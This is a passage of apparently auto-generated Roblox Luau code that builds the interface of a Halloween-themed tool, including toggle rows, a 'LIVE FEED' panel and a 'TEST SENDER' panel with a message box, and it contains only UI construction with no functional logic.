-- UICorner_316 (UICorner)
G.UICorner_316 = Instance.new("UICorner")
G.UICorner_316.Parent = G.Frame_433

-- Frame_434 (Frame)
G.Frame_434 = Instance.new("Frame")
G.Frame_434.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_434.BackgroundTransparency = 0.10000000149011612
G.Frame_434.BorderSizePixel = 0
G.Frame_434.LayoutOrder = 4
G.Frame_434.Size = UDim2.new(1, 0, 0, 31)
G.Frame_434.Parent = G.Frame_421

-- UICorner_317 (UICorner)
G.UICorner_317 = Instance.new("UICorner")
G.UICorner_317.Parent = G.Frame_434

-- UIStroke_36 (UIStroke)
G.UIStroke_36 = Instance.new("UIStroke")
G.UIStroke_36.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_36.Transparency = 0.30000001192092896
G.UIStroke_36.Parent = G.Frame_434

-- TextLabel_19 (TextLabel)
G.TextLabel_19 = Instance.new("TextLabel")
G.TextLabel_19.BackgroundTransparency = 1
G.TextLabel_19.Position = UDim2.new(0, 12, 0, 0)
G.TextLabel_19.Size = UDim2.new(1, -56, 1, 0)
G.TextLabel_19.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_19.Text = "IGNORE SYSTEM PHRASES"
G.TextLabel_19.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextLabel_19.TextSize = 11
G.TextLabel_19.TextTruncate = Enum.TextTruncate.AtEnd
G.TextLabel_19.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_19.Parent = G.Frame_434

-- Frame_435 (Frame)
G.Frame_435 = Instance.new("Frame")
G.Frame_435.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_435.BorderSizePixel = 0
G.Frame_435.Position = UDim2.new(1, -46, 0.5, -9)
G.Frame_435.Size = UDim2.new(0, 36, 0, 18)
G.Frame_435.Parent = G.Frame_434

-- UICorner_318 (UICorner)
G.UICorner_318 = Instance.new("UICorner")
G.UICorner_318.CornerRadius = UDim.new(0, 9)
G.UICorner_318.Parent = G.Frame_435

-- Frame_436 (Frame)
G.Frame_436 = Instance.new("Frame")
G.Frame_436.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_436.BorderSizePixel = 0
G.Frame_436.Position = UDim2.new(0, 20, 0.5, -7)
G.Frame_436.Size = UDim2.new(0, 14, 0, 14)
G.Frame_436.Parent = G.Frame_435

-- UICorner_319 (UICorner)
G.UICorner_319 = Instance.new("UICorner")
G.UICorner_319.CornerRadius = UDim.new(0, 7)
G.UICorner_319.Parent = G.Frame_436

-- TextButton_29 (TextButton)
G.TextButton_29 = Instance.new("TextButton")
G.TextButton_29.BackgroundTransparency = 1
G.TextButton_29.Size = UDim2.new(1, 0, 1, 0)
G.TextButton_29.Text = ""
G.TextButton_29.Parent = G.Frame_434

-- UIScale_38 (UIScale)
G.UIScale_38 = Instance.new("UIScale")
G.UIScale_38.Parent = G.Frame_434

-- Frame_437 (Frame)
G.Frame_437 = Instance.new("Frame")
G.Frame_437.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_437.BackgroundTransparency = 1
G.Frame_437.BorderSizePixel = 0
G.Frame_437.Size = UDim2.new(1, 0, 1, 0)
G.Frame_437.ZIndex = 4
G.Frame_437.Parent = G.Frame_434

-- UICorner_320 (UICorner)
G.UICorner_320 = Instance.new("UICorner")
G.UICorner_320.Parent = G.Frame_437

-- Frame_438 (Frame)
G.Frame_438 = Instance.new("Frame")
G.Frame_438.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_438.BackgroundTransparency = 0.10000000149011612
G.Frame_438.BorderSizePixel = 0
G.Frame_438.LayoutOrder = 6
G.Frame_438.Size = UDim2.new(1, 0, 0, 31)
G.Frame_438.Parent = G.Frame_421

-- UICorner_321 (UICorner)
G.UICorner_321 = Instance.new("UICorner")
G.UICorner_321.Parent = G.Frame_438

-- UIStroke_37 (UIStroke)
G.UIStroke_37 = Instance.new("UIStroke")
G.UIStroke_37.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_37.Transparency = 0.30000001192092896
G.UIStroke_37.Parent = G.Frame_438

-- TextLabel_20 (TextLabel)
G.TextLabel_20 = Instance.new("TextLabel")
G.TextLabel_20.BackgroundTransparency = 1
G.TextLabel_20.Position = UDim2.new(0, 12, 0, 0)
G.TextLabel_20.Size = UDim2.new(1, -100, 1, 0)
G.TextLabel_20.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_20.Text = "DUO MODE (WITH RIDDLER)"
G.TextLabel_20.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_20.TextSize = 11
G.TextLabel_20.TextTruncate = Enum.TextTruncate.AtEnd
G.TextLabel_20.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_20.Parent = G.Frame_438

-- Frame_439 (Frame)
G.Frame_439 = Instance.new("Frame")
G.Frame_439.BackgroundColor3 = Color3.fromRGB(48, 36, 54)
G.Frame_439.BorderSizePixel = 0
G.Frame_439.Position = UDim2.new(1, -46, 0.5, -9)
G.Frame_439.Size = UDim2.new(0, 36, 0, 18)
G.Frame_439.Parent = G.Frame_438

-- UICorner_322 (UICorner)
G.UICorner_322 = Instance.new("UICorner")
G.UICorner_322.CornerRadius = UDim.new(0, 9)
G.UICorner_322.Parent = G.Frame_439

-- Frame_440 (Frame)
G.Frame_440 = Instance.new("Frame")
G.Frame_440.BackgroundColor3 = Color3.fromRGB(234, 226, 214)
G.Frame_440.BorderSizePixel = 0
G.Frame_440.Position = UDim2.new(0, 2, 0.5, -7)
G.Frame_440.Size = UDim2.new(0, 14, 0, 14)
G.Frame_440.Parent = G.Frame_439

-- UICorner_323 (UICorner)
G.UICorner_323 = Instance.new("UICorner")
G.UICorner_323.CornerRadius = UDim.new(0, 7)
G.UICorner_323.Parent = G.Frame_440

-- TextButton_30 (TextButton)
G.TextButton_30 = Instance.new("TextButton")
G.TextButton_30.BackgroundTransparency = 1
G.TextButton_30.Size = UDim2.new(1, 0, 1, 0)
G.TextButton_30.Text = ""
G.TextButton_30.Parent = G.Frame_438

-- UIScale_39 (UIScale)
G.UIScale_39 = Instance.new("UIScale")
G.UIScale_39.Parent = G.Frame_438

-- Frame_441 (Frame)
G.Frame_441 = Instance.new("Frame")
G.Frame_441.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_441.BackgroundTransparency = 1
G.Frame_441.BorderSizePixel = 0
G.Frame_441.Size = UDim2.new(1, 0, 1, 0)
G.Frame_441.ZIndex = 4
G.Frame_441.Parent = G.Frame_438

-- UICorner_324 (UICorner)
G.UICorner_324 = Instance.new("UICorner")
G.UICorner_324.Parent = G.Frame_441

-- TextLabel_21 (TextLabel)
G.TextLabel_21 = Instance.new("TextLabel")
G.TextLabel_21.BackgroundTransparency = 1
G.TextLabel_21.Position = UDim2.new(1, -84, 0, 0)
G.TextLabel_21.Size = UDim2.new(0, 30, 0, 31)
G.TextLabel_21.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_21.Text = "0/2"
G.TextLabel_21.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_21.TextSize = 10
G.TextLabel_21.TextXAlignment = Enum.TextXAlignment.Right
G.TextLabel_21.Parent = G.Frame_438

-- Feed (Frame)
G.Feed = Instance.new("Frame")
G.Feed.Name = "Feed"
G.Feed.Active = true
G.Feed.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Feed.BorderSizePixel = 0
G.Feed.ClipsDescendants = true
G.Feed.Size = UDim2.new(0, 322, 0, 320)
G.Feed.Visible = false
G.Feed.Parent = G.TracedHalloween

-- UICorner_325 (UICorner)
G.UICorner_325 = Instance.new("UICorner")
G.UICorner_325.CornerRadius = UDim.new(0, 14)
G.UICorner_325.Parent = G.Feed

-- UIGradient_10 (UIGradient)
G.UIGradient_10 = Instance.new("UIGradient")
G.UIGradient_10.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, Color3.fromRGB(20, 12, 30)), ColorSequenceKeypoint.new(0.69999998807907104, Color3.fromRGB(8, 6, 11)), ColorSequenceKeypoint.new(1, Color3.fromRGB(13, 9, 18))})
G.UIGradient_10.Rotation = 90
G.UIGradient_10.Parent = G.Feed

-- UIStroke_38 (UIStroke)
G.UIStroke_38 = Instance.new("UIStroke")
G.UIStroke_38.Color = Color3.fromRGB(214, 104, 36)
G.UIStroke_38.Thickness = 1.5
G.UIStroke_38.Transparency = 0.44999998807907104
G.UIStroke_38.Parent = G.Feed

-- Pop_3 (UIScale)
G.Pop_3 = Instance.new("UIScale")
G.Pop_3.Name = "Pop"
G.Pop_3.Parent = G.Feed

-- Frame_442 (Frame)
G.Frame_442 = Instance.new("Frame")
G.Frame_442.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_442.BorderSizePixel = 0
G.Frame_442.Size = UDim2.new(1, 0, 0, 44)
G.Frame_442.Parent = G.Feed

-- UICorner_326 (UICorner)
G.UICorner_326 = Instance.new("UICorner")
G.UICorner_326.CornerRadius = UDim.new(0, 14)
G.UICorner_326.Parent = G.Frame_442

-- Frame_443 (Frame)
G.Frame_443 = Instance.new("Frame")
G.Frame_443.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_443.BorderSizePixel = 0
G.Frame_443.Position = UDim2.new(0, 0, 1, -14)
G.Frame_443.Size = UDim2.new(1, 0, 0, 14)
G.Frame_443.Parent = G.Frame_442

-- Frame_444 (Frame)
G.Frame_444 = Instance.new("Frame")
G.Frame_444.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_444.BorderSizePixel = 0
G.Frame_444.Position = UDim2.new(0, 0, 1, -1)
G.Frame_444.Size = UDim2.new(1, 0, 0, 1)
G.Frame_444.ZIndex = 2
G.Frame_444.Parent = G.Frame_442

-- UIGradient_11 (UIGradient)
G.UIGradient_11 = Instance.new("UIGradient")
G.UIGradient_11.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 0.30000001192092896, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_11.Parent = G.Frame_444

-- Frame_445 (Frame)
G.Frame_445 = Instance.new("Frame")
G.Frame_445.BackgroundColor3 = Color3.fromRGB(236, 150, 84)
G.Frame_445.BorderSizePixel = 0
G.Frame_445.Position = UDim2.new(0, -70, 1, -1)
G.Frame_445.Size = UDim2.new(0, 70, 0, 1)
G.Frame_445.ZIndex = 3
G.Frame_445.Parent = G.Frame_442

-- UIGradient_12 (UIGradient)
G.UIGradient_12 = Instance.new("UIGradient")
G.UIGradient_12.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 1, 0), NumberSequenceKeypoint.new(0.5, 0.15000000596046448, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_12.Parent = G.Frame_445

-- ImageLabel_3 (ImageLabel)
G.ImageLabel_3 = Instance.new("ImageLabel")
G.ImageLabel_3.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.ImageLabel_3.BorderSizePixel = 0
G.ImageLabel_3.Position = UDim2.new(0, 12, 0.5, -12)
G.ImageLabel_3.Size = UDim2.new(0, 24, 0, 24)
G.ImageLabel_3.Image = "rbxthumb://type=Asset&id=129730513254619&w=150&h=150"
G.ImageLabel_3.ScaleType = Enum.ScaleType.Crop
G.ImageLabel_3.Parent = G.Frame_442

-- UICorner_327 (UICorner)
G.UICorner_327 = Instance.new("UICorner")
G.UICorner_327.CornerRadius = UDim.new(0, 12)
G.UICorner_327.Parent = G.ImageLabel_3

-- UIStroke_39 (UIStroke)
G.UIStroke_39 = Instance.new("UIStroke")
G.UIStroke_39.Color = Color3.fromRGB(214, 104, 36)
G.UIStroke_39.Thickness = 1.5
G.UIStroke_39.Transparency = 0.20000000298023224
G.UIStroke_39.Parent = G.ImageLabel_3

-- TextLabel_22 (TextLabel)
G.TextLabel_22 = Instance.new("TextLabel")
G.TextLabel_22.BackgroundTransparency = 1
G.TextLabel_22.Position = UDim2.new(0, 44, 0, 0)
G.TextLabel_22.Size = UDim2.new(1, -132, 1, 0)
G.TextLabel_22.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextLabel_22.Text = "LIVE FEED"
G.TextLabel_22.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextLabel_22.TextSize = 15
G.TextLabel_22.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_22.Parent = G.Frame_442

-- Frame_446 (Frame)
G.Frame_446 = Instance.new("Frame")
G.Frame_446.BackgroundColor3 = Color3.fromRGB(116, 186, 96)
G.Frame_446.BorderSizePixel = 0
G.Frame_446.Position = UDim2.new(1, -158, 0.5, -4)
G.Frame_446.Size = UDim2.new(0, 8, 0, 8)
G.Frame_446.Parent = G.Frame_442

-- UICorner_328 (UICorner)
G.UICorner_328 = Instance.new("UICorner")
G.UICorner_328.CornerRadius = UDim.new(0, 4)
G.UICorner_328.Parent = G.Frame_446

-- TextLabel_23 (TextLabel)
G.TextLabel_23 = Instance.new("TextLabel")
G.TextLabel_23.BackgroundTransparency = 1
G.TextLabel_23.Position = UDim2.new(1, -166, 0, 0)
G.TextLabel_23.Size = UDim2.new(0, 72, 0, 44)
G.TextLabel_23.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextLabel_23.Text = "0 caught"
G.TextLabel_23.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_23.TextSize = 10
G.TextLabel_23.TextXAlignment = Enum.TextXAlignment.Right
G.TextLabel_23.Parent = G.Frame_442

-- TextButton_31 (TextButton)
G.TextButton_31 = Instance.new("TextButton")
G.TextButton_31.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_31.BorderSizePixel = 0
G.TextButton_31.Position = UDim2.new(1, -82, 0.5, -11)
G.TextButton_31.Size = UDim2.new(0, 40, 0, 22)
G.TextButton_31.AutoButtonColor = false
G.TextButton_31.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_31.Text = "Clear"
G.TextButton_31.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_31.TextSize = 10
G.TextButton_31.Parent = G.Frame_442

-- UICorner_329 (UICorner)
G.UICorner_329 = Instance.new("UICorner")
G.UICorner_329.Parent = G.TextButton_31

-- UIStroke_40 (UIStroke)
G.UIStroke_40 = Instance.new("UIStroke")
G.UIStroke_40.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_40.Transparency = 0.20000000298023224
G.UIStroke_40.Parent = G.TextButton_31

-- UIScale_40 (UIScale)
G.UIScale_40 = Instance.new("UIScale")
G.UIScale_40.Parent = G.TextButton_31

-- Frame_447 (Frame)
G.Frame_447 = Instance.new("Frame")
G.Frame_447.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_447.BackgroundTransparency = 1
G.Frame_447.BorderSizePixel = 0
G.Frame_447.Size = UDim2.new(1, 0, 1, 0)
G.Frame_447.ZIndex = 4
G.Frame_447.Parent = G.TextButton_31

-- UICorner_330 (UICorner)
G.UICorner_330 = Instance.new("UICorner")
G.UICorner_330.Parent = G.Frame_447

-- TextButton_32 (TextButton)
G.TextButton_32 = Instance.new("TextButton")
G.TextButton_32.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_32.BorderSizePixel = 0
G.TextButton_32.Position = UDim2.new(1, -32, 0.5, -11)
G.TextButton_32.Size = UDim2.new(0, 22, 0, 22)
G.TextButton_32.AutoButtonColor = false
G.TextButton_32.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_32.Text = "X"
G.TextButton_32.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_32.TextSize = 12
G.TextButton_32.Parent = G.Frame_442

-- UICorner_331 (UICorner)
G.UICorner_331 = Instance.new("UICorner")
G.UICorner_331.Parent = G.TextButton_32

-- UIStroke_41 (UIStroke)
G.UIStroke_41 = Instance.new("UIStroke")
G.UIStroke_41.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_41.Transparency = 0.20000000298023224
G.UIStroke_41.Parent = G.TextButton_32

-- UIScale_41 (UIScale)
G.UIScale_41 = Instance.new("UIScale")
G.UIScale_41.Parent = G.TextButton_32

-- Frame_448 (Frame)
G.Frame_448 = Instance.new("Frame")
G.Frame_448.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_448.BackgroundTransparency = 1
G.Frame_448.BorderSizePixel = 0
G.Frame_448.Size = UDim2.new(1, 0, 1, 0)
G.Frame_448.ZIndex = 4
G.Frame_448.Parent = G.TextButton_32

-- UICorner_332 (UICorner)
G.UICorner_332 = Instance.new("UICorner")
G.UICorner_332.Parent = G.Frame_448

-- ScrollingFrame (ScrollingFrame)
G.ScrollingFrame = Instance.new("ScrollingFrame")
G.ScrollingFrame.BackgroundTransparency = 1
G.ScrollingFrame.BorderSizePixel = 0
G.ScrollingFrame.Position = UDim2.new(0, 11, 0, 50)
G.ScrollingFrame.Size = UDim2.new(1, -18, 1, -56)
G.ScrollingFrame.AutomaticCanvasSize = Enum.AutomaticSize.Y
G.ScrollingFrame.CanvasSize = UDim2.new(0, 0, 0, 0)
G.ScrollingFrame.ScrollBarImageColor3 = Color3.fromRGB(214, 104, 36)
G.ScrollingFrame.ScrollBarImageTransparency = 0.30000001192092896
G.ScrollingFrame.ScrollBarThickness = 3
G.ScrollingFrame.ScrollingDirection = Enum.ScrollingDirection.Y
G.ScrollingFrame.Parent = G.Feed

-- UIListLayout_4 (UIListLayout)
G.UIListLayout_4 = Instance.new("UIListLayout")
G.UIListLayout_4.Padding = UDim.new(0, 6)
G.UIListLayout_4.SortOrder = Enum.SortOrder.LayoutOrder
G.UIListLayout_4.Parent = G.ScrollingFrame

-- TextLabel_24 (TextLabel)
G.TextLabel_24 = Instance.new("TextLabel")
G.TextLabel_24.BackgroundTransparency = 1
G.TextLabel_24.LayoutOrder = 999
G.TextLabel_24.Size = UDim2.new(1, 0, 0, 34)
G.TextLabel_24.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Medium, Enum.FontStyle.Normal)
G.TextLabel_24.Text = "the graveyard is quiet..."
G.TextLabel_24.TextColor3 = Color3.fromRGB(150, 138, 152)
G.TextLabel_24.TextSize = 11
G.TextLabel_24.Parent = G.ScrollingFrame

-- Test (Frame)
G.Test = Instance.new("Frame")
G.Test.Name = "Test"
G.Test.Active = true
G.Test.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Test.BorderSizePixel = 0
G.Test.ClipsDescendants = true
G.Test.Size = UDim2.new(0, 300, 0, 178)
G.Test.Visible = false
G.Test.Parent = G.TracedHalloween

-- UICorner_333 (UICorner)
G.UICorner_333 = Instance.new("UICorner")
G.UICorner_333.CornerRadius = UDim.new(0, 14)
G.UICorner_333.Parent = G.Test

-- UIGradient_13 (UIGradient)
G.UIGradient_13 = Instance.new("UIGradient")
G.UIGradient_13.Color = ColorSequence.new({ColorSequenceKeypoint.new(0, Color3.fromRGB(20, 12, 30)), ColorSequenceKeypoint.new(0.69999998807907104, Color3.fromRGB(8, 6, 11)), ColorSequenceKeypoint.new(1, Color3.fromRGB(13, 9, 18))})
G.UIGradient_13.Rotation = 90
G.UIGradient_13.Parent = G.Test

-- UIStroke_42 (UIStroke)
G.UIStroke_42 = Instance.new("UIStroke")
G.UIStroke_42.Color = Color3.fromRGB(214, 104, 36)
G.UIStroke_42.Thickness = 1.5
G.UIStroke_42.Transparency = 0.44999998807907104
G.UIStroke_42.Parent = G.Test

-- Pop_4 (UIScale)
G.Pop_4 = Instance.new("UIScale")
G.Pop_4.Name = "Pop"
G.Pop_4.Parent = G.Test

-- Frame_449 (Frame)
G.Frame_449 = Instance.new("Frame")
G.Frame_449.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_449.BorderSizePixel = 0
G.Frame_449.Size = UDim2.new(1, 0, 0, 44)
G.Frame_449.Parent = G.Test

-- UICorner_334 (UICorner)
G.UICorner_334 = Instance.new("UICorner")
G.UICorner_334.CornerRadius = UDim.new(0, 14)
G.UICorner_334.Parent = G.Frame_449

-- Frame_450 (Frame)
G.Frame_450 = Instance.new("Frame")
G.Frame_450.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_450.BorderSizePixel = 0
G.Frame_450.Position = UDim2.new(0, 0, 1, -14)
G.Frame_450.Size = UDim2.new(1, 0, 0, 14)
G.Frame_450.Parent = G.Frame_449

-- Frame_451 (Frame)
G.Frame_451 = Instance.new("Frame")
G.Frame_451.BackgroundColor3 = Color3.fromRGB(214, 104, 36)
G.Frame_451.BorderSizePixel = 0
G.Frame_451.Position = UDim2.new(0, 0, 1, -1)
G.Frame_451.Size = UDim2.new(1, 0, 0, 1)
G.Frame_451.ZIndex = 2
G.Frame_451.Parent = G.Frame_449

-- UIGradient_14 (UIGradient)
G.UIGradient_14 = Instance.new("UIGradient")
G.UIGradient_14.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 0.30000001192092896, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_14.Parent = G.Frame_451

-- Frame_452 (Frame)
G.Frame_452 = Instance.new("Frame")
G.Frame_452.BackgroundColor3 = Color3.fromRGB(236, 150, 84)
G.Frame_452.BorderSizePixel = 0
G.Frame_452.Position = UDim2.new(0, -70, 1, -1)
G.Frame_452.Size = UDim2.new(0, 70, 0, 1)
G.Frame_452.ZIndex = 3
G.Frame_452.Parent = G.Frame_449

-- UIGradient_15 (UIGradient)
G.UIGradient_15 = Instance.new("UIGradient")
G.UIGradient_15.Transparency = NumberSequence.new({NumberSequenceKeypoint.new(0, 1, 0), NumberSequenceKeypoint.new(0.5, 0.15000000596046448, 0), NumberSequenceKeypoint.new(1, 1, 0)})
G.UIGradient_15.Parent = G.Frame_452

-- ImageLabel_4 (ImageLabel)
G.ImageLabel_4 = Instance.new("ImageLabel")
G.ImageLabel_4.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.ImageLabel_4.BorderSizePixel = 0
G.ImageLabel_4.Position = UDim2.new(0, 12, 0.5, -12)
G.ImageLabel_4.Size = UDim2.new(0, 24, 0, 24)
G.ImageLabel_4.Image = "rbxthumb://type=Asset&id=129730513254619&w=150&h=150"
G.ImageLabel_4.ScaleType = Enum.ScaleType.Crop
G.ImageLabel_4.Parent = G.Frame_449

-- UICorner_335 (UICorner)
G.UICorner_335 = Instance.new("UICorner")
G.UICorner_335.CornerRadius = UDim.new(0, 12)
G.UICorner_335.Parent = G.ImageLabel_4

-- UIStroke_43 (UIStroke)
G.UIStroke_43 = Instance.new("UIStroke")
G.UIStroke_43.Color = Color3.fromRGB(214, 104, 36)
G.UIStroke_43.Thickness = 1.5
G.UIStroke_43.Transparency = 0.20000000298023224
G.UIStroke_43.Parent = G.ImageLabel_4

-- TextLabel_25 (TextLabel)
G.TextLabel_25 = Instance.new("TextLabel")
G.TextLabel_25.BackgroundTransparency = 1
G.TextLabel_25.Position = UDim2.new(0, 44, 0, 0)
G.TextLabel_25.Size = UDim2.new(1, -132, 1, 0)
G.TextLabel_25.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextLabel_25.Text = "TEST SENDER"
G.TextLabel_25.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextLabel_25.TextSize = 15
G.TextLabel_25.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_25.Parent = G.Frame_449

-- TextButton_33 (TextButton)
G.TextButton_33 = Instance.new("TextButton")
G.TextButton_33.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_33.BorderSizePixel = 0
G.TextButton_33.Position = UDim2.new(1, -28, 0.5, -11)
G.TextButton_33.Size = UDim2.new(0, 22, 0, 22)
G.TextButton_33.AutoButtonColor = false
G.TextButton_33.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
G.TextButton_33.Text = "X"
G.TextButton_33.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextButton_33.TextSize = 12
G.TextButton_33.Parent = G.Frame_449

-- UICorner_336 (UICorner)
G.UICorner_336 = Instance.new("UICorner")
G.UICorner_336.Parent = G.TextButton_33

-- UIStroke_44 (UIStroke)
G.UIStroke_44 = Instance.new("UIStroke")
G.UIStroke_44.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_44.Transparency = 0.20000000298023224
G.UIStroke_44.Parent = G.TextButton_33

-- UIScale_42 (UIScale)
G.UIScale_42 = Instance.new("UIScale")
G.UIScale_42.Parent = G.TextButton_33

-- Frame_453 (Frame)
G.Frame_453 = Instance.new("Frame")
G.Frame_453.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
G.Frame_453.BackgroundTransparency = 1
G.Frame_453.BorderSizePixel = 0
G.Frame_453.Size = UDim2.new(1, 0, 1, 0)
G.Frame_453.ZIndex = 4
G.Frame_453.Parent = G.TextButton_33

-- UICorner_337 (UICorner)
G.UICorner_337 = Instance.new("UICorner")
G.UICorner_337.Parent = G.Frame_453

-- Frame_454 (Frame)
G.Frame_454 = Instance.new("Frame")
G.Frame_454.BackgroundTransparency = 1
G.Frame_454.Position = UDim2.new(0, 12, 0, 50)
G.Frame_454.Size = UDim2.new(1, -24, 1, -58)
G.Frame_454.Parent = G.Test

-- UIListLayout_5 (UIListLayout)
G.UIListLayout_5 = Instance.new("UIListLayout")
G.UIListLayout_5.Padding = UDim.new(0, 8)
G.UIListLayout_5.SortOrder = Enum.SortOrder.LayoutOrder
G.UIListLayout_5.Parent = G.Frame_454

-- Frame_455 (Frame)
G.Frame_455 = Instance.new("Frame")
G.Frame_455.BackgroundColor3 = Color3.fromRGB(19, 14, 23)
G.Frame_455.BackgroundTransparency = 0.10000000149011612
G.Frame_455.BorderSizePixel = 0
G.Frame_455.LayoutOrder = 1
G.Frame_455.Size = UDim2.new(1, 0, 0, 54)
G.Frame_455.Parent = G.Frame_454

-- UICorner_338 (UICorner)
G.UICorner_338 = Instance.new("UICorner")
G.UICorner_338.CornerRadius = UDim.new(0, 9)
G.UICorner_338.Parent = G.Frame_455

-- UIStroke_45 (UIStroke)
G.UIStroke_45 = Instance.new("UIStroke")
G.UIStroke_45.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_45.Transparency = 0.30000001192092896
G.UIStroke_45.Parent = G.Frame_455

-- TextLabel_26 (TextLabel)
G.TextLabel_26 = Instance.new("TextLabel")
G.TextLabel_26.BackgroundTransparency = 1
G.TextLabel_26.Position = UDim2.new(0, 11, 0, 6)
G.TextLabel_26.Size = UDim2.new(1, -16, 0, 12)
G.TextLabel_26.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextLabel_26.Text = "MESSAGE"
G.TextLabel_26.TextColor3 = Color3.fromRGB(214, 104, 36)
G.TextLabel_26.TextSize = 9
G.TextLabel_26.TextXAlignment = Enum.TextXAlignment.Left
G.TextLabel_26.Parent = G.Frame_455

-- TextBox_2 (TextBox)
G.TextBox_2 = Instance.new("TextBox")
G.TextBox_2.BackgroundColor3 = Color3.fromRGB(11, 8, 14)
G.TextBox_2.BorderSizePixel = 0
G.TextBox_2.Position = UDim2.new(0, 9, 0, 20)
G.TextBox_2.Size = UDim2.new(1, -18, 0, 26)
G.TextBox_2.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Heavy, Enum.FontStyle.Normal)
G.TextBox_2.Text = ""
G.TextBox_2.TextColor3 = Color3.fromRGB(234, 226, 214)
G.TextBox_2.TextSize = 13
G.TextBox_2.TextXAlignment = Enum.TextXAlignment.Left
G.TextBox_2.ClearTextOnFocus = false
G.TextBox_2.PlaceholderColor3 = Color3.fromRGB(150, 138, 152)
G.TextBox_2.PlaceholderText = "type a fake announcement..."
G.TextBox_2.Parent = G.Frame_455

-- UICorner_339 (UICorner)
G.UICorner_339 = Instance.new("UICorner")
G.UICorner_339.CornerRadius = UDim.new(0, 7)
G.UICorner_339.Parent = G.TextBox_2

-- UIStroke_46 (UIStroke)
G.UIStroke_46 = Instance.new("UIStroke")
G.UIStroke_46.Color = Color3.fromRGB(48, 36, 54)
G.UIStroke_46.Thickness = 1.2000000476837158
G.UIStroke_46.Transparency = 0.25
G.UIStroke_46.Parent = G.TextBox_2

-- UIPadding_2 (UIPadding)
G.UIPadding_2 = Instance.new("UIPadding")
G.UIPadding_2.PaddingLeft = UDim.new(0, 9)
G.UIPadding_2.PaddingRight = UDim.new(0, 9)
G.UIPadding_2.Parent = G.TextBox_2

-- Frame_456 (Frame)
G.Frame_456 = Instance.new("Frame")
G.Frame_456.BackgroundTransparency = 1
G.Frame_456.LayoutOrder = 2
G.Frame_456.Size = UDim2.new(1, 0, 0, 34)
G.Frame_456.Parent = G.Frame_454

-- TextButton_34 (TextButton)
G.TextButton_34 = Instance.new("TextButton")
G.TextButton_34.BackgroundColor3 = Color3.fromRGB(31, 23, 37)
G.TextButton_34.BorderSizePixel = 0
G.TextButton_34.Size = UDim2.new(0.40000000596046448, -4, 1, 0)
G.TextButton_34.AutoButtonColor = false
G.TextButton_34.FontFace = Font.new("rbxasset://fonts/families/GothamSSm.json", Enum.FontWeight.Bold, Enum.FontStyle.Normal)
